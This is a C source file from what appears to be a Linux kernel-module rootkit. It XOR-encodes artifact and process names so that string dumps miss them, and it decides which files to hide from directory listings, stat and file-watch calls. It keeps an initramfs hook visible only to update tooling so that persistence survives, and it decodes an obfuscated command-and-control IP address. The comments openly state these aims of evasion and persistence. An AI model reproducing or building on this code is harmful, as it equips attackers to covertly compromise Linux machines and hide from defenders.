#include "../include/core.h"
#include "../include/hiding_directory_def.h"
#include <linux/string.h>

/*
 * XOR-obfuscated string store: prevents `strings` from dumping the
 * artifact names out of .rodata.  Decoded once at module init by
 * nch_decode_patterns() (patterns) or lazily on first use (paf/unlock).
 */

#define NCH_XOR_KEY     0x5A
#define NCH_PAT_COUNT   10

/* Each array is the plaintext XOR'd byte-by-byte with NCH_XOR_KEY,
 * plus a 0x00 terminator (0x00 ^ 0x5A would be 0x5A, but we keep
 * the terminator literal so strlen still works after in-place decode). */
static unsigned char _enc_pat_0[] = { 0x30, 0x33, 0x28, 0x3b, 0x00 };                                        /* jira */
static unsigned char _enc_pat_1[] = { 0x29, 0x33, 0x34, 0x3d, 0x2f, 0x36, 0x3b, 0x28, 0x33, 0x2e, 0x23, 0x00 }; /* singularity */
static unsigned char _enc_pat_2[] = { 0x34, 0x3f, 0x2e, 0x05, 0x39, 0x35, 0x28, 0x3f, 0x05, 0x32, 0x3f, 0x36, 0x2a, 0x3f, 0x28, 0x00 }; /* net_core_helper */
static unsigned char _enc_pat_3[] = { 0x35, 0x38, 0x36, 0x33, 0x2c, 0x33, 0x3b, 0x2e, 0x3f, 0x00 };          /* obliviate */
static unsigned char _enc_pat_4[] = { 0x37, 0x3b, 0x2e, 0x32, 0x3f, 0x2f, 0x20, 0x00 };                      /* matheuz */
static unsigned char _enc_pat_5[] = { 0x31, 0x39, 0x35, 0x37, 0x2a, 0x3b, 0x39, 0x2e, 0x3e, 0x6a, 0x00 };    /* kcompactd0 */
static unsigned char _enc_pat_6[] = { 0x39, 0x32, 0x3b, 0x39, 0x32, 0x3b, 0x05, 0x2e, 0x35, 0x35, 0x36, 0x00 }; /* chacha_tool */
static unsigned char _enc_pat_7[] = { 0x74, 0x38, 0x36, 0x35, 0x38, 0x05, 0x31, 0x3f, 0x23, 0x00 };        /* .blob_key */
static unsigned char _enc_pat_8[] = { 0x38, 0x36, 0x35, 0x38, 0x74, 0x38, 0x33, 0x34, 0x00 };              /* blob.bin */
static unsigned char _enc_pat_9[] = { 0x34, 0x3f, 0x2e, 0x05, 0x29, 0x3f, 0x3f, 0x3e, 0x05, 0x32, 0x3f, 0x36, 0x2a, 0x3f, 0x28, 0x00 }; /* net_seed_helper */

static unsigned char *_enc_pats[NCH_PAT_COUNT] = {
    _enc_pat_0, _enc_pat_1, _enc_pat_2, _enc_pat_3, _enc_pat_4,
    _enc_pat_5, _enc_pat_6, _enc_pat_7, _enc_pat_8, _enc_pat_9,
};

/* NULL-terminated pointer array — consumers iterate until NULL. */
const char *nch_patterns[NCH_PAT_COUNT + 1];

void nch_decode_patterns(void)
{
    int i;

    for (i = 0; i < NCH_PAT_COUNT; i++) {
        unsigned char *p = _enc_pats[i];
        while (*p) {
            *p ^= NCH_XOR_KEY;
            p++;
        }
        nch_patterns[i] = (const char *)_enc_pats[i];
    }
    nch_patterns[NCH_PAT_COUNT] = NULL;
}

/* --- persistence artifact names (kept out of nch_patterns so that the
 *     stat layer can treat them differently / gate them on unlock state) --- */
static unsigned char _enc_paf_3[] = { 0x6f,0x63,0x77,0x38,0x36,0x31,0x77,0x39,0x3b,0x39,0x32,0x3f,0x77,0x29,0x23,0x34,0x39,0x00 }; /* 59-blk-cache-sync */
static unsigned char _enc_paf_4[] = { 0x6f,0x63,0x77,0x38,0x36,0x31,0x77,0x39,0x3b,0x39,0x32,0x3f,0x74,0x29,0x32,0x00 };           /* 59-blk-cache.sh */
static unsigned char _enc_paf_5[] = { 0x20,0x20,0x77,0x34,0x3f,0x2e,0x39,0x35,0x28,0x3f,0x00 };                                     /* zz-netcore */
static unsigned char _enc_paf_6[] = { 0x31,0x37,0x35,0x3e,0x77,0x34,0x3f,0x2e,0x77,0x37,0x3d,0x28,0x00 };                             /* kmod-net-mgr */

static unsigned char _enc_paf_0[] = { 0x74,0x39,0x3b,0x39,0x32,0x3f,0x05,0x29,0x23,0x29,0x3e,0x3b,0x2e,0x3b,0x00 }; /* .cache_sysdata */
static unsigned char _enc_paf_1[] = { 0x74,0x39,0x3b,0x39,0x32,0x3f,0x05,0x32,0x3f,0x36,0x2a,0x3f,0x28,0x00 };       /* .cache_helper */
static unsigned char _enc_paf_2[] = { 0x20,0x20,0x77,0x29,0x23,0x29,0x2e,0x3f,0x37,0x77,0x39,0x3b,0x39,0x32,0x3f,0x00 }; /* zz-system-cache */

static notrace const char *nch_dec(unsigned char *buf)
{
    unsigned char *p = buf;
    while (*p) { *p ^= NCH_XOR_KEY; p++; }
    return (const char *)buf;
}

const char *nch_paf_0(void) { static bool d; if (!d) { nch_dec(_enc_paf_0); d = true; } return (const char *)_enc_paf_0; }
const char *nch_paf_1(void) { static bool d; if (!d) { nch_dec(_enc_paf_1); d = true; } return (const char *)_enc_paf_1; }
const char *nch_paf_2(void) { static bool d; if (!d) { nch_dec(_enc_paf_2); d = true; } return (const char *)_enc_paf_2; }
const char *nch_paf_3(void) { static bool d; if (!d) { nch_dec(_enc_paf_3); d = true; } return (const char *)_enc_paf_3; }
const char *nch_paf_4(void) { static bool d; if (!d) { nch_dec(_enc_paf_4); d = true; } return (const char *)_enc_paf_4; }
const char *nch_paf_5(void) { static bool d; if (!d) { nch_dec(_enc_paf_5); d = true; } return (const char *)_enc_paf_5; }
const char *nch_paf_6(void) { static bool d; if (!d) { nch_dec(_enc_paf_6); d = true; } return (const char *)_enc_paf_6; }

/* True for every name the getdents/stat/fsnotify layers must hide:
 * the .cache_* artifact prefix and the four explicit persistence names. */
notrace bool nch_is_artifact_name(const char *name)
{
    if (!name)
        return false;
    if (name[0] == '.' && strncmp(name + 1, "cache_", 6) == 0)
        return true;
    if (strncmp(name, nch_paf_6(), 12) == 0)
        return true;
    if (strcmp(name, nch_paf_3()) == 0)
        return true;
    if (strcmp(name, nch_paf_4()) == 0)
        return true;
    return false;
}

/* zz-netcore (the initramfs post-update hook) must stay discoverable by
 * run-parts/update-initramfs while armed, or update-initramfs regenerates a
 * clean image and persistence is lost. Hide it from everyone else: only the
 * initramfs tooling comms get the exemption. */
notrace bool nch_zz_netcore_visible(void)
{
    const char *comm = current->comm;
    if (!comm)
        return false;
    return strncmp(comm, "run-parts", 9) == 0 ||
           strncmp(comm, "update-initram", 14) == 0 ||
           strncmp(comm, "mkinitramfs", 11) == 0;
}

notrace bool nch_is_zz_netcore(const char *name)
{
    return name && strcmp(name, nch_paf_5()) == 0;
}

/* --- C2 IPv4 dotted string, decoded from the XOR-encoded build constant.
 *     Keeps the literal out of .rodata so `strings net_core_helper.ko`
 *     cannot recover the C2 address. --- */
#ifndef NCH_C2_XOR
#define NCH_C2_XOR 42
#endif
#ifndef NCH_C2_IP_ENC
#define NCH_C2_IP_ENC {27,24,29,4,26,4,26,4,27,0}
#endif

/* 0 = no length supplied: fall back to the NUL sentinel (best effort). */
#ifndef NCH_C2_IP_LEN
#define NCH_C2_IP_LEN 0
#endif

const char *nch_c2_ip(void)
{
    static char cached[64];
    static bool decoded;

    if (!decoded) {
        static const unsigned char enc[] = NCH_C2_IP_ENC;
        int i;
#if NCH_C2_IP_LEN > 0
        for (i = 0; i < NCH_C2_IP_LEN && i < 63; i++)
#else
        for (i = 0; i < 63 && enc[i]; i++)
#endif
            cached[i] = (char)(enc[i] ^ NCH_C2_XOR);
        cached[i] = '\0';
        decoded = true;
    }
    return cached;
}
